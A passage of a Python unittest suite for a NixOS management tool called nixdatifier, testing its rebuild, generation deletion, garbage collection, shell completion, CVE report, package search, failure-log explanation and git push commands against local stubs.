        self.cli_run("commands", "add", "Rebuild", 'echo "mode=$NIXDATIFIER_REBUILD_MODE"; exit 3')
        plan = json.loads(self.cli_run("--json", "--flake", str(flake), "rebuild", "plan").stdout)
        self.assertTrue(plan["custom"])
        self.assertEqual(plan["source"], "custom")
        result = self.cli_run("--yes", "--flake", str(flake), "rebuild", "test")
        self.assertEqual(result.returncode, 3)
        self.assertIn("mode=test", result.stdout)
        state = json.loads(self.cli_run("--json", "rebuild", "status").stdout)
        self.assertEqual((state["exitCode"], state["source"]), (3, "custom"))
        self.assertFalse(self.calls.exists(), "nh and nixos-rebuild are never touched")

    def test_rebuild_status_before_any_rebuild(self):
        state = json.loads(self.cli_run("--json", "rebuild", "status").stdout)
        self.assertFalse(state["exists"])
        self.assertIn("No rebuild", self.cli_run("rebuild", "status").stdout)

    def test_typo_suggestions_do_not_run_commands(self):
        for args, suggestion in (
            (("generatoins",), "generations"),
            (("--limti", "2", "generations"), "--limit"),
            (("dev", "shwo"), "show"),
            (("persist", "cleanu"), "cleanup"),
            (("help", "generatoins"), "generations"),
            (("udpate",), "update"),
        ):
            with self.subTest(args=args):
                result = self.cli_run(*args)
                self.assertEqual(result.returncode, 2)
                self.assertIn("Did you mean:", result.stderr)
                self.assertIn(suggestion, result.stderr)
                self.assertEqual(result.stdout, "")
        self.assertFalse(self.calls.exists())

    def test_missing_option_value_is_usage_error(self):
        for args in (("--limit",), ("--flake", "--json", "updates")):
            result = self.cli_run(*args)
            self.assertEqual(result.returncode, 2)
            self.assertIn("needs a value", result.stderr)

    def test_generations_without_compgen(self):
        startup = self.root / "bash-startup"
        startup.write_text("enable -n compgen 2>/dev/null || true\n")
        self.env["BASH_ENV"] = str(startup)
        result = self.cli_run("--json", "generations")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(len(json.loads(result.stdout)), 3)

    def test_plain_output_has_no_header(self):
        lines = self.cli_run("--plain", "generations").stdout.splitlines()
        self.assertEqual(len(lines), 3)
        self.assertEqual(lines[0].split("\t")[0], "3")

    def test_changes_need_confirmation_and_refuse_protected_generations(self):
        asked = self.cli_run("delete", "1", stdin=subprocess.DEVNULL)
        self.assertEqual(asked.returncode, 1)
        self.assertIn("--yes", asked.stderr)
        for protected in ("3", "2"):
            result = self.cli_run("--yes", "delete", protected)
            self.assertEqual(result.returncode, 1)
            self.assertIn("cannot be deleted", result.stderr)
        self.assertEqual(self.cli_run("--yes", "delete", "9").returncode, 1)
        self.assertFalse(self.calls.exists())

    def test_delete_runs_command_and_records_history(self):
        result = self.cli_run("--yes", "--priv", "none", "--label", "Deleting…", "delete", "1")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(f"--profile {self.profiles}/system --delete-generations 1", self.calls.read_text())
        entry = json.loads(self.cli_run("--json", "history").stdout)[0]
        self.assertEqual(
            (entry["action"], entry["label"], entry["genNum"], entry["success"]), ("delete", "Deleting…", 1, True)
        )

    def test_dry_run_changes_nothing(self):
        result = self.cli_run("--dry-run", "gc", "--older-than", "14d")
        self.assertEqual(result.returncode, 0)
        self.assertIn("[dry-run]", result.stdout)
        self.assertFalse(self.calls.exists())
        self.assertEqual(json.loads(self.cli_run("--json", "history").stdout), [])

    def test_gc_argument_validation_and_failure_is_recorded(self):
        self.assertEqual(self.cli_run("--yes", "gc", "--older-than", "soon").returncode, 2)
        self.script(self.bin / "nix-collect-garbage", "echo broke >&2; exit 4\n")
        result = self.cli_run("--yes", "--priv", "none", "gc", "--all")
        self.assertEqual(result.returncode, 4)
        entry = json.loads(self.cli_run("--json", "history").stdout)[0]
        self.assertEqual((entry["action"], entry["success"]), ("gc-all", False))
        self.assertIn("broke", entry["output"])

    def test_updates_lists_inputs(self):
        flake = self.root / "flake"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        lock = {
            "nodes": {
                "root": {"inputs": {"a": "a"}},
                "a": {"locked": {"type": "tarball", "rev": "abc", "lastModified": 0}, "original": {"type": "tarball"}},
            }
        }
        (flake / "flake.lock").write_text(json.dumps(lock))
        result = self.cli_run("--json", "--check", "--flake", str(flake), "updates", "--all")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(json.loads(result.stdout)[0]["status"], "pinned")

    def test_abbreviations_aliases_and_help(self):
        self.assertEqual(self.cli_run("--plain", "gen").stdout.splitlines()[0].split("\t")[0], "3")
        self.assertEqual(self.cli_run("ls", "--plain").returncode, 0)
        ambiguous = self.cli_run("s")
        self.assertEqual(ambiguous.returncode, 2)
        self.assertIn("could be", ambiguous.stderr)
        detail = self.cli_run("gc", "--help").stdout
        self.assertIn("--older-than 14d | --all", detail)
        self.assertIn("nixdatifier", self.cli_run("help", "delete").stdout)

    def test_status_is_one_line_and_json_for_scripts(self):
        line = self.cli_run("status").stdout.strip()
        self.assertTrue(line.startswith("gen 3"), line)
        data = json.loads(self.cli_run("--json", "status").stdout)
        self.assertEqual((data["running"], data["booted"], data["generations"]), (3, 2, 3))

    def test_delete_selects_by_keep_and_never_the_protected(self):
        result = self.cli_run("--dry-run", "delete", "--keep", "1")
        self.assertIn("Will delete: 1", result.stderr)
        self.assertNotIn("Will delete: 2", result.stderr)
        self.assertIn("--delete-generations 1", result.stdout)
        nothing = self.cli_run("--yes", "delete", "--keep", "9")
        self.assertIn("Nothing to delete", nothing.stderr)
        self.assertFalse(self.calls.exists())

    def test_rollback_switches_to_the_generation_before(self):
        result = self.cli_run("--dry-run", "rollback")
        self.assertIn("--switch-generation 2", result.stdout)

    def test_json_change_prints_one_result_object(self):
        result = self.cli_run("--yes", "--json", "--priv", "none", "delete", "1")
        self.assertEqual(json.loads(result.stdout), {"ok": True, "action": "delete", "exitCode": 0, "generation": 1})
        self.assertIn("done", result.stderr)

    def test_secrets_lists_names_but_never_values(self):
        deployed = self.root / "run-secrets"
        deployed.mkdir()
        (deployed / "wifi").write_text("hunter2")
        source = self.root / "secrets.yaml"
        source.write_text(
            "wifi: ENC[AES256_GCM,data:xx]\nsops:\n    version: 3.9.0\n    age:\n        - recipient: age1abc\n"
        )
        result = self.cli_run("--json", "secrets", "--secrets", str(deployed), "--source", str(source))
        self.assertNotIn("hunter2", result.stdout)
        data = json.loads(result.stdout)
        self.assertEqual(data["deployed"]["names"], ["wifi"])
        self.assertEqual(
            (data["source"]["encryption"], data["source"]["type"], data["source"]["recipients"]),
            ("encrypted", "age", 1),
        )

    def test_completion_scripts_are_valid(self):
        bash = self.cli_run("completion", "bash").stdout
        self.assertEqual(subprocess.run(["bash", "-n"], input=bash, text=True, check=False).returncode, 0)
        self.assertIn("__nixdatifier_candidates", self.cli_run("completion", "fish").stdout)
        self.assertEqual(self.cli_run("completion", "tcsh").returncode, 2)

    def test_completion_suggests_both_diff_generations(self):
        for words in (("diff", ""), ("diff", "3", ""), ("--json", "diff", "3", ""), ("gen", "--generation", "")):
            with self.subTest(words=words):
                result = self.cli_run("_complete", *words)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(result.stdout.splitlines(), ["3", "2", "1"])
        self.assertEqual(self.cli_run("_complete", "diff", "3", "2", "").stdout, "")
        self.assertEqual(self.cli_run("_complete", "diff", "3", "2").stdout, "2\n")
        self.assertFalse(self.calls.exists())

    def test_completion_commands_options_and_flake_inputs(self):
        self.assertEqual(self.cli_run("_complete", "gener").stdout, "generations\n")
        self.assertEqual(self.cli_run("_complete", "diff", "--gen").stdout, "--generation\n")
        self.assertEqual(self.cli_run("_complete", "dev", "sh").stdout, "show\nshells\n")
        flake = self.root / "flake"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        (flake / "flake.lock").write_text(
            json.dumps({"nodes": {"root": {"inputs": {"nixpkgs": "nixpkgs", "home-manager": "hm"}}}})
        )
        self.assertEqual(self.cli_run("_complete", "--flake", str(flake), "update", "nix").stdout, "nixpkgs\n")

    def test_bash_completion_uses_invoked_executable_without_compgen(self):
        completion = self.root / "completion.bash"
        completion.write_text(self.cli_run("completion", "bash").stdout)
        result = subprocess.run(
            [
                "bash",
                "-c",
                'source "$1"; enable -n compgen 2>/dev/null || true; COMP_WORDS=("$2" diff 3 ""); COMP_CWORD=3; _nixdatifier; printf "%s\\n" "${COMPREPLY[@]}"',
                "bash",
                str(completion),
                self.cli,
            ],
            env=self.env,
            text=True,
            capture_output=True,
            check=False,
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(result.stdout.splitlines(), ["3", "2", "1"])

    @unittest.skipUnless(shutil.which("zsh"), "zsh is not installed")
    def test_zsh_completion_when_sourced_and_autoloaded(self):
        completion = self.root / "_nixdatifier"
        completion.write_text(self.cli_run("completion", "zsh").stdout)
        for setup in ('source "$1"', 'fpath=("${1:h}" $fpath); autoload -Uz _nixdatifier'):
            result = subprocess.run(
                [
                    "zsh",
                    "-f",
                    "-c",
                    "autoload -Uz compinit; compinit -D; "
                    + setup
                    + '; compadd() { print -rl -- "${@:2}"; }; words=("$2" diff 3 ""); CURRENT=4; _nixdatifier',
                    "zsh",
                    str(completion),
                    self.cli,
                ],
                env=self.env,
                text=True,
                capture_output=True,
                check=False,
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(result.stdout.splitlines(), ["3", "2", "1"])

    def test_completion_install_is_idempotent_and_per_shell(self):
        home = self.root / "home"
        home.mkdir()
        self.env["HOME"] = str(home)
        self.env.pop("ZDOTDIR", None)
        self.env["XDG_CONFIG_HOME"] = str(home / ".config")
        for shell, target in (("bash", ".bashrc"), ("zsh", ".zshrc")):
            for _ in range(2):
                result = self.cli_run("--yes", "completion", "install", shell)
                self.assertEqual(result.returncode, 0, result.stderr)
            text = (home / target).read_text()
            self.assertEqual(text.count(f"completion {shell}"), 1)
        self.assertEqual(self.cli_run("--yes", "completion", "install", "fish").returncode, 0)
        self.assertIn("__nixdatifier_candidates", (home / ".config/fish/completions/nixdatifier.fish").read_text())
        self.assertEqual(self.cli_run("--yes", "completion", "install", "tcsh").returncode, 2)
        dry = self.cli_run("--dry-run", "completion", "install", "bash")
        self.assertEqual(dry.returncode, 0)

    def test_clean_defaults_spare_recent_generations_then_collects(self):
        result = self.cli_run("--yes", "--priv", "none", "clean")
        self.assertEqual(result.returncode, 0, result.stderr)
        calls = self.calls.read_text()
        self.assertNotIn("--delete-generations", calls)
        self.assertIn("nix-collect-garbage", calls)

    def test_menu_is_listed_and_bare_command_without_terminal_is_usage(self):
        self.assertIn("menu", self.cli_run("--help").stdout)
        self.assertEqual(self.cli_run().returncode, 2)
        self.assertEqual(self.cli_run("switch").returncode, 2)

    def tui_run(self, *args, **extra_env):
        state = self.root / "tui-state"
        state.mkdir(exist_ok=True)
        env = {**self.env, "NXD_STATE": str(state), "NXD_CACHE": str(state), "NO_COLOR": "1", **extra_env}
        return subprocess.run(
            [str(Path(self.cli).parent / "tui"), *args],
            env=env,
            text=True,
            capture_output=True,
            timeout=15,
            check=False,
        )

    def test_tui_without_terminal_is_usage(self):
        self.assertEqual(self.tui_run().returncode, 2)

    def test_tui_lists_generations_with_next_boot_and_booted(self):
        rows = [line.split("\t") for line in self.tui_run("_gens").stdout.splitlines()]
        self.assertEqual([r[0] for r in rows], ["3", "2", "1"])
        self.assertIn("next boot", rows[0][1])
        self.assertIn("booted", rows[1][1])

    def test_tui_compare_base_cycles_previous_booted_next_boot(self):
        labels = []
        for _ in range(3):
            self.tui_run("_cyclemode")
            labels.append(self.tui_run("_modelabel").stdout.strip())
        self.assertEqual(labels, ["vs booted", "vs next boot", "vs previous"])
        self.assertIn("no earlier generation", self.tui_run("_gendiff", "1").stdout)
        self.tui_run("_cyclemode")
        self.assertIn("booted generation itself", self.tui_run("_gendiff", "2").stdout)

    def test_tui_change_filters_cycle_and_reload_the_kept_rows(self):
        state = self.root / "tui-state"
        state.mkdir(exist_ok=True)
        (state / "filter").write_text("all\n")
        actions = [self.tui_run("_filter", "next", NXD_CHANGES=str(state / "rows")).stdout for _ in range(4)]
        self.assertIn("grep -a \\^A", actions[0])
        self.assertIn("grep -a \\^R", actions[1])
        self.assertIn("grep -a \\^C", actions[2])
        self.assertTrue(actions[3].startswith("reload(cat "))

    def test_persist_reports_helper_errors_instead_of_empty_tables(self):
        result = self.cli_run("persist", "ls", "/definitely/not/persistent")
        self.assertEqual(result.returncode, 1)
        self.assertEqual(result.stdout, "")

    def test_unknown_command_is_a_usage_error(self):
        self.assertEqual(self.cli_run("frobnicate").returncode, 2)
        self.assertIn("Usage:", self.cli_run("--help").stdout)

    def cve_setup(self):
        """A fake vulnix, and the running system pointed at generation 3."""
        tools = Path(self.cli).parent
        current = self.root / "current"
        current.symlink_to(self.root / "store3")
        for name in ("nixdatifier", "cve"):
            path = tools / name
            path.write_text(path.read_text().replace("/run/current-system", str(current)))
        found = [
            vulnix_entry("openssl-3.6.5", ["CVE-2026-1"], scores={"CVE-2026-1": 9.8}),
            vulnix_entry("zstd-1.5.7", ["CVE-2025-3"], scores={"CVE-2025-3": 5.3}),
            vulnix_entry("jq-1.8.2", whitelisted=["CVE-2024-5"], scores={"CVE-2024-5": 2.0}),
        ]
        (self.root / "found.json").write_text(json.dumps(found))
        self.env["NIXDATIFIER_VULNIX"] = self.script(
            self.bin / "fake-vulnix",
            f"echo \"$*\" >> '{self.root / 'vulnix-calls'}'; [[ $1 == --version ]] && {{ echo 'vulnix 1.12.4'; exit 0; }}\n"
            f"case \" $* \" in *' -C '*) cat '{self.root / 'found.json'}' ;; *) echo '[]' ;; esac; exit 2\n",
        )

    def test_cve_command_formats(self):
        self.cve_setup()
        status = json.loads(self.cli_run("--json", "cve", "status").stdout)
        self.assertEqual((status["scanner"], status["scanned"], status["last"]), ("vulnix", False, None))
        self.assertIn("none yet", self.cli_run("--color", "never", "cve", "status").stdout)
        result = self.cli_run("--json", "cve")
        self.assertEqual(result.returncode, 2, result.stderr)  # a critical one
        report = json.loads(result.stdout)
        self.assertIsNone(report["generation"])
        self.assertEqual(report["counts"]["critical"], 1)
        self.assertEqual(report["cves"], 2)
        self.assertEqual(
            set(report),
            {
                "generation",
                "storePath",
                "scannedAt",
                "stale",
                "scanner",
                "whitelist",
                "counts",
                "cves",
                "whitelisted",
                "affectedPackages",
                "packages",
            },
        )
        text = self.cli_run("--color", "never", "cve").stdout
        self.assertIn("(running system)", text)
        self.assertIn("1 critical, 1 medium: 2 CVEs in 2 packages (1 whitelisted, --all lists them)", text)
        self.assertRegex(text, r"openssl +3\.6\.5 +CVE-2026-1 +9\.8 +critical")
        self.assertNotIn("CVE-2024-5", text)
        self.assertIn("CVE-2024-5", self.cli_run("--color", "never", "cve", "--all").stdout)
        plain = self.cli_run("--plain", "cve").stdout.splitlines()
        self.assertEqual(plain[0].split("\t"), ["openssl", "3.6.5", "CVE-2026-1", "9.8", "critical"])
        self.assertEqual(len(plain), 2)
        generation = json.loads(self.cli_run("--json", "--generation", "2", "cve").stdout)
        self.assertEqual(generation["generation"], 2)
        self.assertEqual(generation["storePath"], str(self.root / "store2"))
        self.assertEqual(self.cli_run("--generation", "9", "cve").returncode, 1)
        last = json.loads(self.cli_run("--json", "cve", "status").stdout)["last"]
        self.assertEqual(last["counts"]["critical"], 1)
        # Only medium and lower: exit 0.
        (self.root / "found.json").write_text(
            json.dumps([vulnix_entry("zstd-1.5.7", ["CVE-2025-3"], scores={"CVE-2025-3": 5.3})])
        )
        self.assertEqual(self.cli_run("--refresh", "--quiet", "cve").returncode, 0)
        # No scanner: an error with the way to get one, and nothing in status.
        self.env["NIXDATIFIER_VULNIX"] = str(self.root / "no-vulnix")
        missing = self.cli_run("cve")
        self.assertEqual(missing.returncode, 1)
        self.assertIn("cve_nix_run on", missing.stderr)
        self.assertEqual(json.loads(self.cli_run("--json", "cve", "status").stdout)["scanner"], "")

    def test_cve_settings_are_shared_and_validated(self):
        self.assertIn("on or off", self.cli_run("config", "set", "cve_nix_run", "maybe").stderr)
        window = {"cveNixRun": True, "cveWhitelist": "/etc/vulnix.toml"}
        self.cli_run("config", "sync", "pull", json.dumps(window))
        self.assertEqual(self.cli_run("config", "get", "cve_nix_run").stdout.strip(), "on")
        self.assertEqual(self.cli_run("config", "get", "cve_whitelist").stdout.strip(), "/etc/vulnix.toml")
        self.cli_run("config", "unset", "cve_nix_run")
        later = json.loads(self.cli_run("config", "sync", "pull", json.dumps(window)).stdout)
        self.assertIs(later["cveNixRun"], False)  # clearing restores the default in the window
        self.assertEqual(later["cveWhitelist"], "/etc/vulnix.toml")
        # The saved key reaches the helper: nix run is allowed.
        self.cli_run("config", "set", "cve_nix_run", "on")
        self.env["NIXDATIFIER_VULNIX"] = str(self.root / "no-vulnix")
        self.assertEqual(json.loads(self.cli_run("--json", "cve", "status").stdout)["scanner"], "nix-run")

    def test_preview_compares_vulnerabilities_once_scanned(self):
        self.cve_setup()
        tools = Path(self.cli).parent
        flake = self.root / "flake"
        flake.mkdir()
        (flake / "flake.nix").write_text("{}")
        (flake / "flake.lock").write_text("{}")
        store = self.root / "nixstore"
        store.mkdir()
        self.env["NIXDATIFIER_STORE_DIR"] = str(store)
        drv = store / ("t" * 32 + "-nixos-system-host-26.11.drv")
        drv.write_text("Derive()")
        self.script(
            tools / "flake-probe",
            "printf 'nixpkgs\\tok\\taaaaaaa\\tbbbbbbb\\t1700000000\\thttps://github.com/NixOS/nixpkgs\\tgithub:NixOS/nixpkgs/bbbbbbb\\t\\n'\n",
        )
        self.script(
            tools / "dry-run-preview",
            f"printf 'SUMMARY\\t100\\t200\\t1\\t1\\nTOPLEVEL\\t{drv}\\nfetch\\topenssl\\t3.6.5\\t3.6.6\\n'\n",
        )
        self.script(self.bin / "nix-store", f"echo '{store}/{'o' * 32}-openssl-3.6.6.drv'\n")
        before = json.loads(self.cli_run("--json", "--flake", str(flake), "preview", "nixpkgs").stdout)
        self.assertIsNone(before["cve"])  # never the first, long scan on its own
        self.assertEqual([p["name"] for p in before["packages"]], ["openssl"])
        hint = self.cli_run("--color", "never", "--flake", str(flake), "preview", "nixpkgs").stdout
        self.assertIn("Scan the running system once (nixdatifier cve)", hint)
        self.cli_run("--quiet", "cve")
        after = json.loads(self.cli_run("--json", "--flake", str(flake), "preview", "nixpkgs").stdout)
        self.assertEqual([(e["package"], e["id"]) for e in after["cve"]["fixed"]], [("openssl", "CVE-2026-1")])
        self.assertEqual(after["cve"]["introduced"], [])
        text = self.cli_run("--color", "never", "--flake", str(flake), "preview", "nixpkgs").stdout
        self.assertIn("Known vulnerabilities (CVEs): fixes 1 (1 critical) · introduces 0", text)
        self.assertIn("fixed       CVE-2026-1  critical 9.8  openssl 3.6.5 → 3.6.6", text)


class Search(HelperCase):
    """tools/sh/search against a channel made of two small files."""

    def setUp(self):
        super().setUp()
        channel = self.root / "channels" / "nixos-test"
        channel.mkdir(parents=True)

        def package(description, version, **meta):
            return {"meta": {"available": True, "description": description, **meta}, "name": "x", "version": version}

        packages = {
            "firefox": package('A "quoted" browser \\\\ C:\\\\', "1.0", homepage="https://a.example"),
            "firefox-esr": package("Web browser", "0.9", homepage=["https://b.example", "https://c.example"]),
            "emacsPackages.firefox": package("Emacs", "3"),
            "kdenlive": package("Free video editor", "25"),
        }
        text = json.dumps({"packages": packages, "version": 2}, separators=(",", ":"), sort_keys=True)
        (channel / "packages.json.br").write_text(text)
        option = {"declarations": ["nixos/x.nix"], "loc": [], "readOnly": False}
        options = {
            "hardware.bluetooth.enable": {**option, "type": "boolean", "description": "Bluetooth\nsupport."},
            "services.x.bluetoothName": {
                **option,
                "type": "string",
                "description": "Name",
                "example": {"_type": "literalExpression", "text": '"me"'},
            },
        }
        (channel / "options.json.br").write_text(json.dumps(options))
        self.channel = channel
        self.env.update(
            NIXDATIFIER_CHANNELS_URL=f"file://{self.root}/channels", NIXDATIFIER_SEARCH_CHANNEL="nixos-test"
        )

    def find(self, kind, *words, limit="10"):
        result = self.run_helper("search", kind, limit, *words)
        self.assertEqual(result.returncode, 0, result.stderr)
        return json.loads(result.stdout)

    def test_packages_best_match_first(self):
        rows = self.find("packages", "Firefox")
        self.assertEqual([r["name"] for r in rows], ["firefox", "firefox-esr", "emacsPackages.firefox"])
        self.assertEqual(rows[0]["description"], 'A "quoted" browser \\\\ C:\\\\')
        self.assertEqual([r["version"] for r in rows], ["1.0", "0.9", "3"])
        self.assertEqual([r["homepage"] for r in rows], ["https://a.example", "https://b.example", ""])
        self.assertEqual(rows[0]["snippet"], "environment.systemPackages = [ pkgs.firefox ];")
        self.assertEqual([r["name"] for r in self.find("packages", "editor", "video")], ["kdenlive"])
        self.assertEqual(self.find("packages", "editor", "nothing"), [])
        self.assertEqual(len(self.find("packages", "firefox", limit="1")), 1)

    def test_options_come_with_a_line_to_paste(self):
        rows = self.find("options", "bluetooth")
        self.assertEqual(rows[0]["snippet"], "hardware.bluetooth.enable = true;")
        self.assertEqual(rows[0]["description"], "Bluetooth support.")
        self.assertEqual(rows[1]["snippet"], 'services.x.bluetoothName = "me";')

    def test_list_is_kept_and_a_failed_fetch_says_so(self):
        self.find("packages", "firefox")
        (self.channel / "packages.json.br").unlink()
        self.assertEqual(len(self.find("packages", "firefox")), 3)
        (self.channel / "options.json.br").unlink()
        failed = self.run_helper("search", "options", "5", "x")
        self.assertEqual(failed.returncode, 3)
        self.assertIn("could not fetch", failed.stderr)

    def test_cli_formats(self):
        def cli(*args):
            return subprocess.run(
                [str(HELPERS / "nixdatifier"), *args],
                env=self.env,
                text=True,
                capture_output=True,
                timeout=15,
                check=False,
            )

        both = json.loads(cli("--json", "search", "bluetooth").stdout)
        self.assertEqual((len(both["packages"]), len(both["options"])), (0, 2))
        self.assertEqual(
            cli("--plain", "search", "packages", "kdenlive").stdout, "package\tkdenlive\t25\tFree video editor\n"
        )
        self.assertIn("pkgs.kdenlive", cli("search", "video").stdout)
        self.assertEqual(cli("search").returncode, 2)


class ExplainFailure(HelperCase):
    """tools/sh/explain-failure: the cause of a failed rebuild, out of its log."""

    def explain(self, log, code="1"):
        result = subprocess.run(
            [str(HELPERS / "explain-failure"), code],
            input=log,
            env=self.env,
            text=True,
            capture_output=True,
            timeout=15,
            check=False,
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        return json.loads(result.stdout)

    def test_failed_build_names_the_package_not_what_needed_it(self):
        old = self.explain(
            "error: builder for '/nix/store/abc-foo-1.2.drv' failed with exit code 2;\n"
            "       last 2 log lines:\n       > cc x.c\n       > x.c:3: nope\n"
            "       For full logs, run 'nix log /nix/store/abc-foo-1.2.drv'.\n"
            "error: 1 dependencies of derivation '/nix/store/zzz-system.drv' failed to build\n"
        )
        self.assertEqual((old["kind"], old["package"]), ("build", "foo-1.2"))
        self.assertEqual(old["lines"], ["cc x.c", "x.c:3: nope"])
        self.assertEqual(old["command"], "nix log /nix/store/abc-foo-1.2.drv")
        new = self.explain(
            "error: Cannot build '/nix/store/zzz-system.drv'.\n       Reason: 1 dependency failed.\n"
            "error: Cannot build '/nix/store/abc-foo-1.2.drv'.\n       Reason: builder failed with exit code 1.\n"
            "       Last 1 log lines:\n       > boom\n"
        )
        self.assertEqual((new["package"], new["lines"]), ("foo-1.2", ["boom"]))

    def test_evaluation_error_points_into_the_configuration(self):
        got = self.explain(
            "error:\n       … while calling the 'head' builtin\n         at /nix/store/xx-source/lib/a.nix:1:2:\n\n"
            "       error: undefined variable 'firefxo'\n       at /nix/store/yy-source/hosts/pc.nix:12:5:\n"
            "           12|     firefxo\n"
        )
        self.assertEqual((got["kind"], got["title"]), ("evaluation", "undefined variable 'firefxo'"))
        self.assertEqual(got["location"], "hosts/pc.nix:12:5")

    def test_common_causes(self):
        cases = {
            "hash": "error: hash mismatch in fixed-output derivation '/nix/store/a-src.drv':\n"
            "  specified: sha256-AAA=\n     got:    sha256-BBB=\n",
            "refused": "error: Package \u2018steam-1\u2019 in /nix/store/a-source/x.nix:5 has an unfree license, refusing to evaluate.\n",
            "assertion": "error:\n  Failed assertions:\n  - A and B conflict\n",
            "units": "activating the configuration...\nwarning: the following units failed: nginx.service\n",
            "space": "error: writing to file: No space left on device\n",
            "untracked": "error: path '/nix/store/a-source/new.nix' does not exist\n",
            "network": "error: unable to download 'https://x': Could not resolve host\n",
            "permission": "sudo: a password is required\n",
            "unknown": "something else\n",
        }
        for kind, log in cases.items():
            with self.subTest(kind):
                got = self.explain(log)
                self.assertEqual(got["kind"], kind)
                self.assertTrue(got["title"])
        self.assertEqual(self.explain(cases["hash"])["command"], "sha256-BBB=")
        self.assertEqual(self.explain(cases["units"])["command"], "systemctl status nginx.service")
        self.assertEqual(self.explain("", "130")["kind"], "stopped")

    def test_progress_carries_the_cause_only_after_a_failure(self):
        run = self.run_helper(
            "rebuild", "exec", "switch", "nh", "x", "--", "bash", "-c", "echo 'error: bad thing'; exit 1"
        )
        self.assertEqual(run.returncode, 1)
        state = json.loads(self.run_helper("rebuild", "progress").stdout)
        self.assertEqual(state["failure"]["title"], "bad thing")
        self.run_helper("rebuild", "exec", "switch", "nh", "x", "--", "true")
        self.assertIsNone(json.loads(self.run_helper("rebuild", "progress").stdout)["failure"])


class ConfigPush(HelperCase):
    """tools/sh/git-push and `nixdatifier push`: commit everything in the config repo, then push."""

    def setUp(self):
        super().setUp()
        gitconfig = self.root / "gitconfig"
        gitconfig.write_text("[user]\n\tname = Test\n\temail = test@example.com\n[init]\n\tdefaultBranch = main\n")
        self.env.update(
            GIT_CONFIG_GLOBAL=str(gitconfig),
            GIT_CONFIG_NOSYSTEM="1",
            XDG_CONFIG_HOME=str(self.root / "config"),
            XDG_STATE_HOME=str(self.root / "state"),
        )
        self.env.pop("NIXDATIFIER_CONFIG", None)
        self.env.pop("NIXDATIFIER_CONFIG_REPO", None)
        self.remote = self.root / "remote.git"
        self.repo = self.root / "nixos-config"
        self.git("init", "-q", "--bare", str(self.remote))
        self.git("init", "-q", str(self.repo))
        (self.repo / "flake.nix").write_text("{ }\n")
        self.git("-C", str(self.repo), "add", "-A")
        self.git("-C", str(self.repo), "commit", "-qm", "init")
        self.git("-C", str(self.repo), "remote", "add", "origin", str(self.remote))
        self.git("-C", str(self.repo), "push", "-q", "-u", "origin", "main")

    def git(self, *args):
        return subprocess.run(
            ["git", *args], env=self.env, text=True, capture_output=True, check=True, timeout=15
        ).stdout

    def cli(self, *args):
        return subprocess.run(
            [str(HELPERS / "nixdatifier"), "--color", "never", "--flake", str(self.repo), *args],
            env=self.env,
            text=True,
            capture_output=True,
            timeout=30,
            check=False,
            stdin=subprocess.DEVNULL,
        )

    def change_files(self):
        (self.repo / "flake.lock").write_text("{}\n")
        (self.repo / "flake.nix").write_text("{ inputs = { }; }\n")
        (self.repo / "modules").mkdir()
        (self.repo / "modules" / "podman.nix").write_text("{ }\n")

    def test_status_helper_lists_changes_and_upstream(self):
        self.change_files()
        result = self.run_helper("git-push", "status", str(self.repo))
        self.assertEqual(result.returncode, 0, result.stderr)
        meta, files, incoming = result.stdout.split("\x1e\n")
        self.assertEqual(incoming, "")
        self.assertIn("branch=main\n", meta)
        self.assertIn("upstream=origin/main\n", meta)
        self.assertIn("ahead=0\n", meta)
        self.assertEqual(sorted(files.splitlines()), [" M flake.nix", "?? flake.lock", "?? modules/podman.nix"])

    def test_status_helper_refuses_a_folder_without_git(self):
        plain = self.root / "plain"
        plain.mkdir()
        result = self.run_helper("git-push", "status", str(plain))
        self.assertEqual(result.returncode, 3)
        self.assertIn("not a git repository", result.stderr)

    def test_status_in_all_formats(self):
        self.change_files()
        data = json.loads(self.cli("--json", "push", "status").stdout)
        self.assertEqual(data["branch"], "main")
        self.assertEqual(data["upstream"], "origin/main")
        self.assertEqual((data["ahead"], data["behind"], data["clean"]), (0, 0, False))
        self.assertIn({"status": "??", "path": "modules/podman.nix"}, data["files"])
        plain = self.cli("--plain", "push", "status").stdout.splitlines()
        self.assertIn("??\tmodules/podman.nix", plain)
        text = self.cli("push", "status").stdout
        self.assertIn("main → origin/main  (0 ahead, 0 behind)", text)
        self.assertIn("Changes  3", text)
        self.assertIn("modified  flake.nix", text)
        self.assertIn("new       modules/podman.nix", text)

    def test_push_commits_everything_and_pushes(self):
        self.change_files()
        result = self.cli("--yes", "push", "--message", "-bump inputs")
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        self.assertIn("→ git add -A", result.stdout)
        self.assertIn("→ git push", result.stdout)
        self.assertEqual(self.git("-C", str(self.repo), "status", "--porcelain"), "")
        self.assertEqual(
            self.git("--git-dir", str(self.remote), "log", "-1", "--format=%s", "main").strip(), "-bump inputs"
        )
        tree = self.git("--git-dir", str(self.remote), "ls-tree", "-r", "--name-only", "main").split()
        self.assertEqual(sorted(tree), ["flake.lock", "flake.nix", "modules/podman.nix"])
        entry = json.loads(self.cli("--json", "history").stdout)[0]
        self.assertEqual((entry["action"], entry["success"]), ("push", True))
        again = self.cli("--json", "--yes", "push")
        self.assertEqual(again.returncode, 0)
        self.assertTrue(json.loads(again.stdout)["ok"])
        self.assertIn("Nothing to push", again.stderr)

    def test_push_sends_commits_that_are_only_ahead(self):
        (self.repo / "a.nix").write_text("{ }\n")
        self.git("-C", str(self.repo), "add", "-A")
        self.git("-C", str(self.repo), "commit", "-qm", "local")
        self.assertEqual(json.loads(self.cli("--json", "push", "status").stdout)["ahead"], 1)
        result = self.cli("--json", "--yes", "push")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(json.loads(result.stdout)["exitCode"], 0)
        self.assertEqual(self.git("--git-dir", str(self.remote), "log", "-1", "--format=%s", "main").strip(), "local")

    def test_push_stops_with_gits_message_when_the_remote_moved(self):
        other = self.root / "other"
        self.git("clone", "-q", str(self.remote), str(other))
        (other / "b.nix").write_text("{ }\n")
        self.git("-C", str(other), "add", "-A")
        self.git("-C", str(other), "commit", "-qm", "elsewhere")
